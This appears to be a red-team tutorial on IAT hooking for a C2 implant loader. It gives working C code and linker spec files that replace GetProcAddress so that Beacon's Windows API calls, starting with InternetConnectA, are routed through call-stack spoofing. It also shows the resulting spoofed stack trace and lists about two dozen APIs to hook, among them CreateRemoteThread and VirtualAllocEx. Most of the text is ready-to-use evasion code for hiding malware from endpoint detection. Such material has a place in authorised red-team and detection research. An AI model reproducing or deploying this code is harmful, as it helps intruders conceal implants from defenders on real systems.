# IAT Hooking

A PICO needs to either have a _go_ entry point (like a loader), or one or more exported functions that can be called from a loader.  A single entry point is okay if the PICO only needs to perform one setup task, but becomes unsuitable if it needs to do multiple.  Since our PICO will expand to require multiple setup steps, we'll create individual exported functions for each.

Let's start with the PICO COFF:

```c
#include <windows.h>
#include "tcg.h"

/**
 * All GetProcAddress calls will use this function.
 * The __resolve_hook intrinsic is controlled in the spec file.
 */
FARPROC WINAPI _GetProcAddress ( HMODULE hModule, LPCSTR lpProcName )
{
    /* lpProcName may be an ordinal */
    if ( ( ULONG_PTR ) lpProcName >> 16 == 0 )
    {
        /* just resolve normally */
        return GetProcAddress ( hModule, lpProcName );
    }

    FARPROC result = __resolve_hook ( ror13hash ( lpProcName ) );

    /*
     * result may still be NULL if
     * it wasn't hooked in the spec
     */
    if ( result != NULL ) {
        return result;
    }

    return GetProcAddress ( hModule, lpProcName );
}

/**
 * This will overwrite the function pointer for GetProcAddress.
 */
void setup_hooks ( IMPORTFUNCS * funcs )
{
    funcs->GetProcAddress = ( __typeof__ ( GetProcAddress ) * ) _GetProcAddress;
}
```

We'll have the loader load this PICO and call _setup_hooks_ _before_ it loads the DLL.  The PICO will replace the function pointer for _GetProcAddress_ to its own internal function, __GetProcAddress_.  Then, as the DLL is being loaded, we can control the addresses that get returned for APIs that Beacon will use, such as InternetConnectA, OpenProcess, and so on.

The hooking is controlled in the spec file, similar to how we did with the loader:

```bash
x64:
    load "bin/pico.x64.o"         # loader the pico COFF
        make object               # turn it into a PICO

    load "bin/hooks.x64.o"        # merge the hooks COFF
        merge

    load "bin/spoof.x64.o"        # merge the spoof COFF
        merge

    load "bin/draugr.x64.bin"     # link the draugr stub
        linkfunc "draugr_stub"

    mergelib "../libtcg.x64.zip"  # we want libtcg too

    # export setup_hooks
    exportfunc "setup_hooks"  "__tag_setup_hooks"

    # add hooks
    addhook "WININET$InternetConnectA" "_InternetConnectA"
    # add as many hooks as you want #

    export
```

pico.spec

The `addhook` command works with the `__resolve_hook` intrinsic in the PICO.  What it essentially does is pre-generate ROR13 hashes for each hook we add in the spec file and inserts them into the __GetProcAddress_ function at link-time.  For the above, that would be:

```
000000000000003A E8DF140000        call    ror13hash
000000000000003F 89C1              mov     %eax,%ecx
0000000000000041 81F90EE84B1E      cmp     $0x1E4B`E80E,%ecx
0000000000000047 7509              jne     0x0000`0000`0000`0052
0000000000000049 488D0521020000    lea     _InternetConnectA,%rax
```

Where 0x1E4BE80E is the ROR13 hash for InternetConnectA.  You then need to add each hook function inside the hook COFF:

```c
#include <windows.h>
#include <wininet.h>
#include "spoof.h"
#include "tcg.h"

DECLSPEC_IMPORT HINTERNET WINAPI WININET$InternetConnectA ( HINTERNET, LPCSTR, INTERNET_PORT, LPCSTR, LPCSTR, DWORD, DWORD, DWORD_PTR );

HINTERNET WINAPI _InternetConnectA ( HINTERNET hInternet, LPCSTR lpszServerName, INTERNET_PORT nServerPort, LPCSTR lpszUserName, LPCSTR lpszPassword, DWORD dwService, DWORD dwFlags, DWORD_PTR dwContext )
{
    FUNCTION_CALL call = { 0 };

    call.function = ( PVOID ) ( WININET$InternetConnectA );
    call.argc     = 8;

    call.args [ 0 ] = spoof_arg ( hInternet );
    call.args [ 1 ] = spoof_arg ( lpszServerName );
    call.args [ 2 ] = spoof_arg ( nServerPort );
    call.args [ 3 ] = spoof_arg ( lpszUserName );
    call.args [ 4 ] = spoof_arg ( lpszPassword );
    call.args [ 5 ] = spoof_arg ( dwService );
    call.args [ 6 ] = spoof_arg ( dwFlags );
    call.args [ 7 ] = spoof_arg ( dwContext );

    return ( HINTERNET ) spoof_call ( &call );
}
```

hooks.c

The final piece is to perform the PICO loading in the loader.  Modify the loader to add a new section to link the PICO, and a new struct that will help us allocate memory for it.  We also want to add the tag that will be used to find the _setup_hooks_ function, and a corresponding type definition.

```c
char _PICO_ [ 0 ] __attribute__ ( ( section ( "pico" ) ) );

typedef struct {
    char data [ 4096 ];
    char code [ 16384 ];
} PICO;

int __tag_setup_hooks ( );

typedef void ( * SETUP_HOOKS ) ( IMPORTFUNCS * funcs );
```

To load a PICO, we simply allocate some RW memory for it and use _PicoLoad_ to copy the data and code sections into that memory.  The code section is then changed from RW to RX.  After the PICO has been loaded, we call its _setup_hooks_ function, which will replace the function pointer for GetProcAddress.

```c
void go ( )
{
    /* populate funcs */
    IMPORTFUNCS funcs;
    funcs.LoadLibraryA   = LoadLibraryA;
    funcs.GetProcAddress = GetProcAddress;

    /* get the pico */
    char * pico_src = GETRESOURCE ( _PICO_ );

    /* allocate memory for it */
    PICO * pico_dst = ( PICO * ) KERNEL32$VirtualAlloc ( NULL, sizeof ( PICO ), MEM_COMMIT | MEM_RESERVE | MEM_TOP_DOWN, PAGE_READWRITE );

    /* load it into memory */
    PicoLoad ( &funcs, pico_src, pico_dst->code, pico_dst->data );

    /* make code section RX */
    DWORD old_protect;
    KERNEL32$VirtualProtect ( pico_dst->code, PicoCodeSize ( pico_src ), PAGE_EXECUTE_READ, &old_protect );

    /* call setup_hooks to overwrite funcs.GetProcAddress */
    ( ( SETUP_HOOKS ) PicoGetExport ( pico_src, pico_dst->code, __tag_setup_hooks ( ) ) ) ( &funcs );

    /* now we can load the DLL */
    ...
}
```

Don't forget to run _pico.spec_ from _loader.spec_ to link the PICO to the loader too.

```bash
x64:
    load "bin/loader.x64.o"
        make pic +gofirst +optimize

    run "services.spec"

    load "bin/hooks.x64.o"
        merge

    load "bin/spoof.x64.o"
        merge

    load "bin/draugr.x64.bin"
        linkfunc "draugr_stub"

    attach   "KERNEL32$VirtualAlloc"   "_VirtualAlloc"
    attach   "KERNEL32$VirtualProtect" "_VirtualProtect"
    attach   "KERNEL32$LoadLibraryA"   "_LoadLibraryA"
    preserve "KERNEL32$LoadLibraryA"   "init_frame_info"

    run "pico.spec"  # process the pico
        link "pico"  # link it to the loader

    push $DLL
        link "dll"

    export
```

loader.spec

Calls that Beacon makes to InternetConnectA are now stack spoofed:

```
 # Child-SP          RetAddr               Call Site
00 00000000`00f1f6b8 00007ffa`916232ea     WININET!InternetConnectA
01 00000000`00f1f6c0 00007ffb`4774e8d7     dfshim!BCL::HashTable::CTable<CCdfTableBuilder<CCdfIdentityDefinitionTableTraits,CCdfTableBuilder<CCdfStringTableTraits<0>,CCdfTableBuilder<CCdfUlongTableTraits,CCdfObjectHoster<Windows::Cms::Rtl::_CMS_CATEGORY_INSTANCE>,CCdfUlongTableWriterTraits>,CCdfTableWriterTraits>,CCdfTableWriterTraits>::CTableTraits>::CBucketChain::FindOrInsertIfNotPresent<Windows::Isolation::Rtl::_DEFINITION_IDENTITY,int>+0x1ea
02 00000000`00f1f740 00007ffb`47d2c53c     KERNEL32!BaseThreadInitThunk+0x17
03 00000000`00f1f770 00000000`00000000     ntdll!RtlUserThreadStart+0x2c
```

To add more APIs, it's just a case of adding the relevant functions to _hooks.c_ and a corresponding entry in _pico.spec_.  Here's a list of recommendations:

- InternetOpenA
- InternetConnectA
- CloseHandle
- CoCreateInstance
- CreateFileMappingA
- CreateProcessA
- CreateRemoteThread
- CreateThread
- DuplicateHandle
- GetThreadContext
- LoadLibraryA
- MapViewOfFile
- OpenProcess
- OpenThread
- ReadProcessMemory
- ResumeThread
- SetThreadContext
- Sleep
- UnmapViewOfFile
- VirtualAlloc
- VirtualAllocEx
- VirtualFree
- VirtualProtect
- VirtualQuery
